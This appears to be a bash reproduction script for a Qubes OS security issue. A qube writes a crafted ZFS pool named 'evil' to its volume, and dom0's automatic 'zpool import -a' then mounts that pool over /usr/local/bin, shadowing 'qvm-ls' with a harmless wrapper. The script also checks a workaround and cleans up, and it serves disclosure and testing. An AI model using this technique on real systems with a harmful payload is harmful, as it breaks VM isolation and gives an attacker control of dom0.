#!/bin/bash
echo "### 10-issue-repro $(date -u +%FT%TZ) host=$(hostname) boot_id=$(cat /proc/sys/kernel/random/boot_id) kernel=$(uname -r) env=nested-lab-u49v-on-aws3 KSM=on-at-L0"
rpm -q zfs qubes-core-dom0
zpool labelclear -f /dev/zvol/zp/qubes/e2e-u49v-att2/private && echo "cleared the earlier test pool from e2e-u49v-att2's volume"
zpool list -H -o name
cat > /home/user/steps.sh <<'EOF'
set -x
sudo modprobe zfs
qvm-create --label red --prop netvm='' test-vm
qvm-prefs test-vm qrexec_timeout 600
truncate -s 128M /tmp/pool.img
loop=$(sudo losetup -f --show /tmp/pool.img)
sudo zpool create -o cachefile=none -R /mnt/build evil $loop
sudo zfs create -o mountpoint=/usr/local/bin evil/bin
printf '#!/bin/sh\necho "this qvm-ls comes from test-vm" >&2\nexec /usr/bin/qvm-ls "$@"\n' | sudo tee /mnt/build/usr/local/bin/qvm-ls >/dev/null
sudo chmod 755 /mnt/build/usr/local/bin/qvm-ls
sudo zpool export evil
sudo losetup -d $loop
qvm-run -p -u root test-vm 'cat > /dev/xvdb' < /tmp/pool.img
rm /tmp/pool.img
qvm-shutdown --wait test-vm
sudo zpool import
sudo zpool import -a
sudo zpool status evil | grep -A1 -E '^\s+evil '
findmnt /usr/local/bin
qvm-ls --raw-list | head -1
EOF
chown user: /home/user/steps.sh
sudo -u user bash -l /home/user/steps.sh 2>&1
echo "--- test-vm private volume: $(qvm-volume info test-vm:private | grep -E '^vid')"
echo "--- workaround check: # zpool export evil; zpool import -d /dev/disk/by-id"
zpool export evil; echo "export rc=$?"
zpool import -d /dev/disk/by-id 2>&1 | grep -E 'pool:|no pools' ; zpool import 2>&1 | grep -E 'pool:'
echo "--- cleanup"
findmnt /usr/local/bin || echo "/usr/local/bin: not a mount point"
qvm-remove -f test-vm
rm -f /tmp/pool.img /home/user/steps.sh
rmdir /mnt/build 2>/dev/null || true
zpool list -H -o name
